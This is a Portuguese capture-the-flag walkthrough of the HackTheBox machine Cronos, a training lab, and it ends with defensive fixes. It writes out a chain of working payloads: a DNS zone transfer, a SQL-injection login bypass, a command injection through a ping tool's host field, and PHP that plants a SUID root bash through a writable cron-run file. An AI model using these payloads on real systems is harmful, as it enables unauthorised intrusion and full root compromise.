# HackTheBox — Cronos

**Dificuldade:** Medium · **OS:** Linux · **Categoria:** dns · sqli · command-injection · cron

A primeira **Medium**: cadeia completa, **tudo na mão** — nada de exploit pronto. Quatro
técnicas encadeadas (DNS → SQLi → RCE → privesc por cron), 100% CLI.

## 1. Recon

```
$ nmap -sT -Pn -p- --min-rate 2500 <target>
22/tcp open  ssh
53/tcp open  domain     <- DNS num servidor web chama atencao
80/tcp open  http
```

## 2. DNS Zone Transfer (AXFR)

Servidor DNS mal configurado permite **transferência de zona** — despeja todos os registros
e revela subdomínios escondidos:

```
$ dig axfr cronos.htb @<target>
cronos.htb.        IN A  ...
admin.cronos.htb.  IN A  ...   <- painel admin
www.cronos.htb.    IN A  ...
ns1.cronos.htb.    IN A  ...
```

Mapeio os vhosts no `/etc/hosts` apontando pro IP real do alvo.

## 3. SQL Injection (bypass de login)

`admin.cronos.htb` é uma tela de login vulnerável a SQLi:

```
username: admin' or '1'='1
password: (qualquer coisa)
```

→ **302 → welcome.php** (autenticado). A query vira
`... WHERE username='admin' or '1'='1' AND password='...'` → sempre verdadeiro.

## 4. Command Injection (RCE)

O `welcome.php` é um "Net Tool v0.1" que executa `ping`/`traceroute` concatenando o campo
**`host`** no shell, sem sanitizar. Injeção clássica:

```
command = ping -c 1
host    = 8.8.8.8; id
→ uid=33(www-data) gid=33(www-data)        # RCE!
```

E já leio a **user flag** (legível por www-data):
```
user.txt -> ********************************   (redigida)
```

## 5. Privesc — cron gravável (root)

`/etc/crontab` roda, **como root e a cada minuto**:
```
* * * * * root php /var/www/laravel/artisan schedule:run
```

E o `artisan` é **gravável por www-data**:
```
-rwxr-xr-x 1 www-data www-data /var/www/laravel/artisan
```

Sobrescrevo o `artisan` com um PHP que cria um **bash SUID root**:
```php
<?php system("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash"); ?>
```

O cron (root) executa em ≤60s → `/tmp/rootbash` vira SUID root:
```
$ /tmp/rootbash -p -c 'id; cat /root/root.txt'
euid=0(root)
root.txt -> ********************************   (redigida)
```

Cadeia completa em [`exploit.sh`](exploit.sh).

## Correção (defesa)

- **DNS:** restringir AXFR a secundários autorizados (`allow-transfer`), não ao mundo.
- **SQLi:** **prepared statements** / parametrização; nunca concatenar input na query.
- **Command injection:** não passar input do usuário pro shell; allowlist de hosts +
  `escapeshellarg()` no mínimo.
- **Cron/privesc:** arquivo executado por root **não** pode ser gravável por um serviço web;
  `www-data` jamais com write em código rodado como root.

Lição da Medium: não existe "o exploit" — existe uma **corrente de pequenos erros de config**.
A defesa é cortar qualquer elo (um só já quebra a cadeia toda).
